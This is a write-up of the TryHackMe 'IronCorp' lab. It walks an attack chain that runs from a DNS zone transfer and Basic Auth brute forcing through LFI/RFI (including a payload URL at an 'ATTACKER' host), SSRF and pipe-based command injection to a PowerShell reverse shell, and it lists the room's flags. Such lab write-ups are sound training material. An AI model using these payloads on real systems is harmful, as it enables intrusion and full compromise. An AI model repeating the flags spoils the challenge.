---
tags:
  - CTF
  - TryHackMe
  - writeup
  - 3
  - command-injection
  - dns-zone-transfer
  - lfi
  - php
  - ssrf
  - windows
  - xampp
difficulty: Hard
platform: TryHackMe
date: 2026-03-22
status: Pwned ✅
---

# IronCorp — TryHackMe

## Flags

| Flag | Value |
|------|-------|
| User | `thm{09b408056a13fc222f33e6e4cf599f8c}` |
| Root | `thm{a1f936a086b367761cc4e7dd6cd2e2bd}` |

---

## Enumeration
### Hosts

```
echo "10.64.177.216 ironcorp.me admin.ironcorp.me internal.ironcorp.me" | sudo tee -a /etc/hosts
```

### Nmap

```bash
nmap -sC -sV -p- --min-rate 5000 10.64.177.216 -Pn
```

```
53/tcp    open  domain        Simple DNS Plus
135/tcp   open  msrpc         Microsoft Windows RPC
3389/tcp  open  ms-wbt-server Microsoft Terminal Services (hostname: WIN-8VMBKF3G815)
8080/tcp  open  http          Microsoft IIS httpd 10.0
11025/tcp open  http          Apache/2.4.41 (Win64) OpenSSL/1.1.1c PHP/7.4.4
```

> [!note] Observation
> Port 11025 discovered manually — not in default nmap scan range.

### DNS Zone Transfer

```bash
dig axfr ironcorp.me @10.64.177.216
```

```
admin.ironcorp.me.     3600  IN  A  127.0.0.1
internal.ironcorp.me.  3600  IN  A  127.0.0.1
```

Both subdomains resolve to `127.0.0.1` — internal only, not directly accessible.

---

## Enumeration

### Port 8080 — IIS

- All requests return the same Dashtreme Admin static Bootstrap template
- Vhost routing confirmed working: `admin.ironcorp.me` and `internal.ironcorp.me` return IIS 404 on unknown paths (different from default dashboard)
- No real backend — purely static HTML

### Port 11025 — Apache/XAMPP/PHP

| URL | Response |
|-----|----------|
| `ironcorp.me:11025` | "Coming Soon" static page |
| `admin.ironcorp.me:11025` | HTTP 401 Basic Auth |
| `internal.ironcorp.me:11025` | HTTP 403 Forbidden |

Gobuster on admin subdomain (with Host header):
```bash
gobuster dir -u http://10.64.177.216:11025 \
  -H "Host: admin.ironcorp.me" \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,html -b 403,404
```

Only static assets found — the real content is behind Basic Auth.

---

## Foothold

### 1. Brute Force HTTP Basic Auth

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  -s 11025 admin.ironcorp.me http-get /
```

**Creds:** `admin:password123`

The admin panel contains a single "Ultimate search bar" with a `?r=` GET parameter.

---

### 2. LFI + RFI Discovery

The `?r=` parameter is passed to PHP `include()` with `.php` appended:

```bash
# Local file include (executes PHP)
curl -u admin:password123 -g "http://admin.ironcorp.me:11025/?r=index"
# → returns index.php content (executed)

# Remote file include (fetches but does NOT execute)
curl -u admin:password123 -g \
  "http://admin.ironcorp.me:11025/?r=http://ATTACKER/shell.php"
# → returns PHP source as plain text
```

**Behaviour:** `include()` executes local `.php` files but only reads remote files as text (`allow_url_include` may be partially configured, or `readfile()` used for remote).

---

### 3. SSRF to Internal Subdomain

Since `internal.ironcorp.me` resolves to `127.0.0.1` and is blocked externally, use the RFI parameter as an SSRF vector:

```bash
curl -u admin:password123 -g \
  "http://admin.ironcorp.me:11025/?r=http://internal.ironcorp.me:11025/name.php?name=test"
```

Response:
```html
<b>My name is: </b><pre>
Equinox
</pre>
```

PHP error message reveals: `E:\xampp\htdocs\internal\name.php on line 8`

> [!note] XAMPP on Non-Standard Drive
> XAMPP is installed on `E:` not `C:`. PHP error messages revealing full paths like `E:\xampp\htdocs\internal\name.php` are critical for understanding the filesystem layout on Windows targets.

---

### 4. Command Injection via `name.php`

```bash
curl -u admin:password123 -g \
  "http://admin.ironcorp.me:11025/?r=http://internal.ironcorp.me:11025/name.php?name=|whoami"
```

Response:
```
nt authority\system
```

**Pipe character (`|`) achieves command injection. Running as NT AUTHORITY\SYSTEM.**

---

### 5. Reverse Shell — Burp Suite Required

> [!warning] curl Breaks Nested URL Parameters
> curl re-encodes nested URL parameters and corrupts chained SSRF payloads. Use Burp Suite Repeater for raw request control when chaining SSRF + command injection.

Generate PowerShell #3 (Base64) payload at [revshells.com](https://www.revshells.com/) with attacker IP and port 4444.

**Listener:**
```bash
rlwrap nc -lvnp 4444
```

**Burp Repeater — raw request:**
```
GET /?r=http%3A%2F%2Finternal.ironcorp.me%3A11025%2Fname.php%3Fname%3D|powershell%2b-ep%2bbypass%2b-e%2b[BASE64] HTTP/1.1
Host: admin.ironcorp.me:11025
Authorization: Basic YWRtaW46cGFzc3dvcmQxMjM=
```

Shell received:
```
PS E:\xampp\htdocs\internal>
```

---

## Post-Exploitation

### User Flag

```powershell
type C:\Users\Administrator\Desktop\user.txt
```
`thm{09b408056a13fc222f33e6e4cf599f8c}`

### Root Flag

```powershell
# SuperAdmin has Deny FullControl for Administrators
# but SYSTEM is the owner — access granted
type C:\Users\SuperAdmin\Desktop\root.txt
```
`thm{a1f936a086b367761cc4e7dd6cd2e2bd}`

---

## Attack Chain

```
DNS Zone Transfer (dig axfr)
└── admin.ironcorp.me + internal.ironcorp.me discovered
    └── Hydra HTTP Basic Auth brute force
        └── admin:password123
            └── LFI via ?r= parameter (include() + .php append)
                └── SSRF → internal.ironcorp.me:11025/name.php
                    └── Command injection via | pipe (name=|cmd)
                        └── NT AUTHORITY\SYSTEM shell (Burp Repeater)
                            ├── user.txt (Administrator Desktop)
                            └── root.txt (SuperAdmin Desktop)
```

---

## Lessons Learned

> [!tip] Always Try DNS Zone Transfer
> `dig axfr` revealed the entire attack surface here — both internal subdomains. It takes seconds to run and can expose subdomains invisible to directory brute-forcing.

- Always run DNS zone transfer (`dig axfr`) — here it revealed the entire attack surface
- **curl vs Burp:** curl re-encodes nested URL parameters; use Burp Repeater for raw request control when chaining SSRF payloads
- SSRF + LFI can pivot through network restrictions to reach internal-only services
- XAMPP running as SYSTEM is a critical misconfiguration — any RCE instantly yields highest privilege
- Windows `Deny FullControl` on `BUILTIN\Administrators` does **not** restrict `NT AUTHORITY\SYSTEM`

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory brute-forcing |
| `Burp Suite` | HTTP proxy / request manipulation |
| `hydra` | Brute-force authentication |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `dig` | DNS enumeration |
| `openssl` | SSL/TLS / crypto operations |

---

*TryHackMe — IronCorp | Pwned*
